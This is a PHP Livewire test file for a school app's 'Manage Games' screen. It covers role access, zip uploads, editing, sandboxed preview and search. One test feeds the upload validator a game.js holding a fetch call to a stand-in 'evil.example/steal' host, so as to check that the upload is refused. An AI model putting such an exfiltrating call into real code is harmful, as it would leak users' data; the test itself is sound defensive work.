<?php

use App\Livewire\SmartClass\Games\Manage;
use App\Models\AcademicSession;
use App\Models\Role;
use App\Models\RoleAbility;
use App\Models\School;
use App\Models\SmartClass\Chapter;
use App\Models\SmartClass\ElibraryClass;
use App\Models\SmartClass\Game;
use App\Models\SmartClass\Subject;
use App\Models\SmartClass\Topic;
use App\Models\User;
use App\Services\SmartClass\GameManager;
use App\Support\Access\ElibraryScope;
use App\Support\Access\ParentScope;
use App\Support\Access\RoleAbilities;
use App\Support\Context\SchoolContext;
use App\Support\Lookups\LookupCatalogue;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Notification;
use Illuminate\Support\Facades\Storage;
use Livewire\Livewire;

/*
| Manage Games, the screen (docs/design/smart-class-games-plan.md 7, 9.3):
| who may open it and which tab, uploading a good zip and a refused one,
| Edit / Move / On-Off / Remove, and the Preview address.
|
| E-library class V: Mathematics with chapter 3 Fractions and its topic
| Adding fractions; Story Books is a general book. The admin manages both
| kinds (shipped defaults); "Games desk" has games.general only; a teacher
| has neither.
*/

if (! function_exists('managePageZip')) {
    /** A game zip (as an upload) with index.html carrying $script, plus $more files. */
    function managePageZip(string $name = 'pizza.zip', string $title = 'Fraction Pizza', string $script = 'requestAnimationFrame(()=>{});', array $more = []): UploadedFile
    {
        $path = tempnam(sys_get_temp_dir(), 'gm');
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $zip->addFromString('index.html', "<!DOCTYPE html><html><head><title>{$title}</title></head><body><canvas></canvas><script>{$script}</script></body></html>");
        $zip->addFromString('img/slice.png', 'png');

        foreach ($more as $file => $bytes) {
            $zip->addFromString($file, $bytes);
        }

        $zip->close();
        $bytes = (string) file_get_contents($path);
        @unlink($path);

        return UploadedFile::fake()->createWithContent($name, $bytes);
    }
}

beforeEach(function () {
    Storage::fake('local');
    Notification::fake();

    $this->school = School::create(['name' => 'Test School', 'board_code' => 'CBSE']);
    AcademicSession::create([
        'school_id' => $this->school->id,
        'name' => '2026-27', 'starts_on' => '2026-04-01', 'ends_on' => '2027-03-31', 'is_current' => true,
    ]);
    app(SchoolContext::class)->forget();
    app(LookupCatalogue::class)->forget();

    $role = fn (string $code) => Role::firstOrCreate(['code' => $code], ['name' => ucfirst($code), 'scope' => 'staff']);
    $this->admin = User::factory()->create(['role_id' => $role('admin')->id]);
    $this->teacher = User::factory()->create(['role_id' => $role('teacher')->id]);

    $desk = $role('games_desk');
    $desk->forceFill(['abilities_configured_at' => now()])->save();
    foreach (['games.view', 'games.general'] as $ability) {
        RoleAbility::query()->create(['role_id' => $desk->id, 'ability' => $ability]);
    }
    $this->desk = User::factory()->create(['role_id' => $desk->id]);

    $this->five = ElibraryClass::factory()->create(['name' => 'Class V']);
    $this->maths = Subject::factory()->inClass($this->five)->create(['name' => 'Mathematics']);
    $this->stories = Subject::factory()->general()->create(['name' => 'Story Books']);
    $this->chapter = Chapter::factory()->create(['subject_id' => $this->maths->id, 'number' => '3', 'name' => 'Fractions']);
    $this->topic = Topic::factory()->create(['chapter_id' => $this->chapter->id, 'name' => 'Adding fractions']);

    app(ParentScope::class)->forget();
    app(ElibraryScope::class)->forget();
    app(RoleAbilities::class)->forget();

    $this->all = ['for_staff' => true, 'for_parents' => true, 'for_students' => true];
});

/** Manage Games with Class V -> Mathematics -> Ch 3 open. */
function manageGamesPage(User $user)
{
    return Livewire::actingAs($user)->test(Manage::class)
        ->set('class', test()->five->id)
        ->set('book', test()->maths->id)
        ->call('openChapter', test()->chapter->id);
}

/** A game on the topic, stored through the service. */
function manageGamesStored(string $title = 'Fraction Pizza', ?int $topic = null): Game
{
    return app(GameManager::class)->upload(test()->admin, [
        'subject_id' => test()->maths->id, 'chapter_id' => test()->chapter->id, 'topic_id' => $topic ?? test()->topic->id,
    ], [['file' => managePageZip(), 'title' => $title]], test()->all)->sole();
}

// ---------------------------------------------------------------- access

it('opens for a games manager with the app-only note and the size limit, and is 403 for anybody else', function () {
    $this->actingAs($this->admin)->get(route('smartclass.games.manage'))->assertOk()
        ->assertSee('Manage Games')
        ->assertSee('Games play in the phone app')
        ->assertSee('Biggest game zip: 2 MB.')
        ->assertSee('Class books')
        ->assertSee('General books');

    $this->actingAs($this->teacher)->get(route('smartclass.games.manage'))->assertForbidden();
    Livewire::actingAs($this->teacher)->test(Manage::class)->assertForbidden();
});

it('shows only the general tab to games.general, and refuses a class book there', function () {
    $page = Livewire::actingAs($this->desk)->test(Manage::class, ['tab' => 'class'])
        ->assertSet('tab', 'general')
        ->assertDontSee('Class books')
        ->set('book', $this->stories->id)
        ->assertSee('On the book itself');

    // A class book cannot be picked on the general tab; its upload is refused.
    $page->set('book', $this->maths->id)->assertSet('book', null);
    $page->set('tab', 'class')->assertSet('tab', 'general');

    $game = manageGamesStored();
    Livewire::actingAs($this->desk)->test(Manage::class)->call('editGame', $game->id)->assertForbidden();
    Livewire::actingAs($this->desk)->test(Manage::class)->call('removeGame', $game->id)->assertForbidden();
    expect($game->fresh()->trashed())->toBeFalse();
});

it('lists the chapters, opens one, and shows its whole-chapter and topic games', function () {
    $game = manageGamesStored('Pizza party');

    manageGamesPage($this->admin)
        ->assertSee('Ch 3 Fractions')
        ->assertSee('Whole chapter')
        ->assertSee('Adding fractions')
        ->assertSee('Pizza party')
        ->assertSee('For Staff, Parents, Students')
        ->assertSeeHtml('dusk="game-'.$game->id.'"')
        ->assertSeeHtml('role="switch"');
});

// ---------------------------------------------------------------- upload

it('uploads a good zip to a topic, named from its <title> when the name is left empty', function () {
    manageGamesPage($this->admin)
        ->call('startUpload', $this->chapter->id, $this->topic->id)
        ->assertSet('drawer', 'upload')
        ->assertSee('Copy prompt')
        ->assertSee('Class V · Mathematics · Ch 3 Fractions · Adding fractions')
        ->set('files', [managePageZip()])
        ->set('titles', [''])
        ->call('saveUpload')
        ->assertHasNoErrors()
        ->assertSet('problem', null)
        ->assertSet('drawer', null);

    $game = Game::query()->sole();
    expect($game->title)->toBe('Fraction Pizza')
        ->and($game->topic_id)->toBe($this->topic->id)
        ->and($game->uploaded_by)->toBe($this->admin->id);
});

it('fills the prompt with the place it is made for', function () {
    $prompt = manageGamesPage($this->admin)->call('startUpload', $this->chapter->id, $this->topic->id)->viewData('prompt');

    expect($prompt)->toContain('Class: Class V')
        ->toContain('Book: Mathematics')
        ->toContain('Chapter: Ch 3 Fractions')
        ->toContain('Topic: Adding fractions')
        ->toContain('window.SchoolGame?.finish({ score, max, stars })')
        ->toContain('window.SchoolGame?.start()')
        ->toContain('Schoolopedia')
        ->not->toContain('{{');
});

it('refuses a zip with a harmful script, says why in the centred box, and saves nothing', function () {
    manageGamesPage($this->admin)
        ->call('startUpload', $this->chapter->id, null)
        ->set('files', [managePageZip('bad.zip', 'Bad', '', ['game.js' => 'fetch("https://evil.example/steal")'])])
        ->call('saveUpload')
        ->assertSet('problem', fn ($p) => is_string($p) && str_contains($p, '“game.js” in “bad.zip” cannot be uploaded: it tries to talk to the internet (fetch).'))
        ->assertSee('This game cannot be uploaded')
        ->call('closeProblem')
        ->assertSet('problem', null);

    expect(Game::query()->count())->toBe(0)
        ->and(Storage::disk('local')->allFiles('smartclass/games'))->toBe([]);
});

it('takes the browser check’s refusal into the same box', function () {
    manageGamesPage($this->admin)
        ->call('showProblem', '“x.zip” has no HTML file.')
        ->assertSet('problem', '“x.zip” has no HTML file.')
        ->assertSee('“x.zip” has no HTML file.');
});

it('needs at least one tick and refuses a class book without a chapter', function () {
    manageGamesPage($this->admin)
        ->call('startUpload', $this->chapter->id, null)
        ->set('files', [managePageZip()])
        ->set('form.for_staff', false)->set('form.for_parents', false)->set('form.for_students', false)
        ->call('saveUpload')
        ->assertHasErrors(['form.readers']);

    manageGamesPage($this->admin)
        ->call('startUpload', null, null)
        ->assertSet('drawer', null);

    expect(Game::query()->count())->toBe(0);
});

it('refuses more than 10 zips at once', function () {
    $zips = array_map(fn ($i) => managePageZip("g{$i}.zip"), range(1, 11));

    manageGamesPage($this->admin)
        ->call('startUpload', $this->chapter->id, null)
        ->set('files', $zips)
        ->assertCount('files', 10);
});

// ------------------------------------------------- edit, move, on/off, remove

it('edits the name and ticks, moves, switches off and removes a game', function () {
    $first = manageGamesStored('First');
    $second = manageGamesStored('Second');

    $page = manageGamesPage($this->admin)
        ->call('editGame', $first->id)
        ->assertSet('form.title', 'First')
        ->set('form.title', 'Pizza slices')
        ->set('form.for_parents', false)
        ->call('saveGame')
        ->assertHasNoErrors()
        ->assertSet('drawer', null);

    expect($first->fresh()->title)->toBe('Pizza slices')
        ->and($first->fresh()->for_parents)->toBeFalse();

    $page->call('moveGame', $second->id, -1);
    expect($second->fresh()->sort_order)->toBeLessThan($first->fresh()->sort_order);

    $page->call('toggleActive', $first->id);
    expect($first->fresh()->is_active)->toBeFalse();

    $page->call('removeGame', $first->id);
    expect($first->fresh()->trashed())->toBeTrue()
        ->and(Game::query()->pluck('id')->all())->toBe([$second->id]);
});

it('refuses an empty name on Edit', function () {
    $game = manageGamesStored();

    manageGamesPage($this->admin)
        ->call('editGame', $game->id)
        ->set('form.title', '')
        ->call('saveGame')
        ->assertHasErrors(['form.title']);
});

it('replaces the file with a good zip and refuses a bad one into the box', function () {
    $game = manageGamesStored();
    $old = $game->sha256;

    manageGamesPage($this->admin)
        ->call('startReplace', $game->id)
        ->set('replacement', managePageZip('v2.zip', 'Pizza v2', 'let a = 2;'))
        ->call('replaceFile')
        ->assertSet('problem', null)
        ->assertSet('drawer', null);

    expect($game->fresh()->sha256)->not->toBe($old)
        ->and($game->fresh()->original_name)->toBe('v2.zip')
        ->and($game->fresh()->title)->toBe('Fraction Pizza');

    manageGamesPage($this->admin)
        ->call('startReplace', $game->id)
        ->set('replacement', managePageZip('v3.zip', 'V3', 'localStorage.setItem("a", 1)'))
        ->call('replaceFile')
        ->assertSet('problem', fn ($p) => is_string($p) && str_contains($p, 'localStorage'));

    expect($game->fresh()->original_name)->toBe('v2.zip');
});

it('gives the Preview a signed address in a sandboxed frame', function () {
    $game = manageGamesStored();

    $page = manageGamesPage($this->admin)->call('preview', $game->id)
        ->assertSet('drawer', 'preview')
        ->assertSeeHtml('sandbox="allow-scripts"')
        // A game that moves its frame to another page (a fake login page) is stopped on the second load.
        ->assertSeeHtml('x-on:load="frameLoaded()"')
        ->assertSeeHtml("setAttribute('src', 'about:blank')")
        ->assertSee('This game tried to open another page, so the preview was stopped.')
        ->assertSee('Cancel');

    expect($page->get('previewUrl'))->toStartWith(url('/smart-class/games/preview/'))
        ->toEndWith('/index.html');
});

it('draws the page at the empty steps without breaking', function () {
    Livewire::actingAs($this->admin)->test(Manage::class)->assertSee('Choose a class');
    Livewire::actingAs($this->admin)->test(Manage::class)->set('class', $this->five->id)->assertSee('Choose a book');
    Livewire::actingAs($this->admin)->test(Manage::class)->set('tab', 'general')->set('book', $this->stories->id)
        ->assertSee('On the book itself')->assertSee('No game here yet.');
});

// ------------------------------------------------------ all uploaded games

it('lists every uploaded game with its class, book, chapter and topic, without picking anything', function () {
    $onTopic = manageGamesStored('Fraction Pizza');
    app(GameManager::class)->upload($this->admin, ['subject_id' => $this->maths->id, 'chapter_id' => $this->chapter->id, 'topic_id' => null],
        [['file' => managePageZip('q.zip'), 'title' => 'Chapter Quiz']], $this->all);
    $general = app(GameManager::class)->upload($this->admin, ['subject_id' => $this->stories->id], [['file' => managePageZip('s.zip'), 'title' => 'Story Hunt']], $this->all)->sole();

    Livewire::actingAs($this->admin)->test(Manage::class)
        ->assertSee('All uploaded games')
        ->assertSee('3 games uploaded')
        ->assertSeeHtml('dusk="all-game-'.$onTopic->id.'"')
        ->assertSeeHtml('dusk="all-game-'.$onTopic->id.'-class"')
        ->assertSeeHtml('dusk="all-game-'.$onTopic->id.'-topic"')
        ->assertSee('Class V')
        ->assertSee('Mathematics')
        ->assertSee('Ch 3 Fractions')
        ->assertSee('Adding fractions')
        ->assertSee('Whole chapter')
        ->assertSee('Story Hunt')
        ->assertSee('General book')
        ->assertSee('On the book itself')
        ->assertDontSeeHtml('dusk="all-game-'.$general->id.'-class"');
});

it('opens the class, book, chapter or topic of a game in the tree above', function () {
    $game = manageGamesStored('Fraction Pizza');

    Livewire::actingAs($this->admin)->test(Manage::class)
        ->call('goTo', $game->id, 'topic')
        ->assertSet('tab', 'class')
        ->assertSet('class', $this->five->id)
        ->assertSet('book', $this->maths->id)
        ->assertSet('chapter', $this->chapter->id)
        ->assertSeeHtml('id="games-topic-'.$this->topic->id.'"')
        ->call('goTo', $game->id, 'book')
        ->assertSet('book', $this->maths->id)
        ->assertSet('chapter', null)
        ->call('goTo', $game->id, 'class')
        ->assertSet('class', $this->five->id)
        ->assertSet('book', null);
});

it('shows games.general only the general books’ games, and refuses a class game’s link', function () {
    $classGame = manageGamesStored('Fraction Pizza');
    $general = app(GameManager::class)->upload($this->admin, ['subject_id' => $this->stories->id], [['file' => managePageZip('s.zip'), 'title' => 'Story Hunt']], $this->all)->sole();

    Livewire::actingAs($this->desk)->test(Manage::class)
        ->assertSee('1 game uploaded')
        ->assertSee('Story Hunt')
        ->assertDontSee('Fraction Pizza')
        ->call('goTo', $general->id, 'book')
        ->assertSet('tab', 'general')
        ->assertSet('book', $this->stories->id)
        ->call('goTo', $classGame->id, 'book')
        ->assertForbidden();
});

it('searches by game, class, book, chapter or topic name, and leaves out removed games', function () {
    manageGamesStored('Fraction Pizza');
    $gone = manageGamesStored('Old Game');
    app(GameManager::class)->removeGame($this->admin, $gone);
    app(GameManager::class)->upload($this->admin, ['subject_id' => $this->stories->id], [['file' => managePageZip('s.zip'), 'title' => 'Story Hunt']], $this->all);

    $page = Livewire::actingAs($this->admin)->test(Manage::class)
        ->assertSee('2 games uploaded')
        ->assertDontSee('Old Game');

    $page->set('search', 'pizza')->assertSee('1 game matches')->assertSee('Fraction Pizza')->assertDontSee('Story Hunt');
    $page->set('search', 'Adding')->assertSee('1 game matches');
    $page->set('search', 'Class V')->assertSee('1 game matches');
    $page->set('search', 'Story Books')->assertSee('Story Hunt')->assertDontSee('Fraction Pizza');
    $page->set('search', 'nothing like this')->assertSee('No game matches your search.');
});
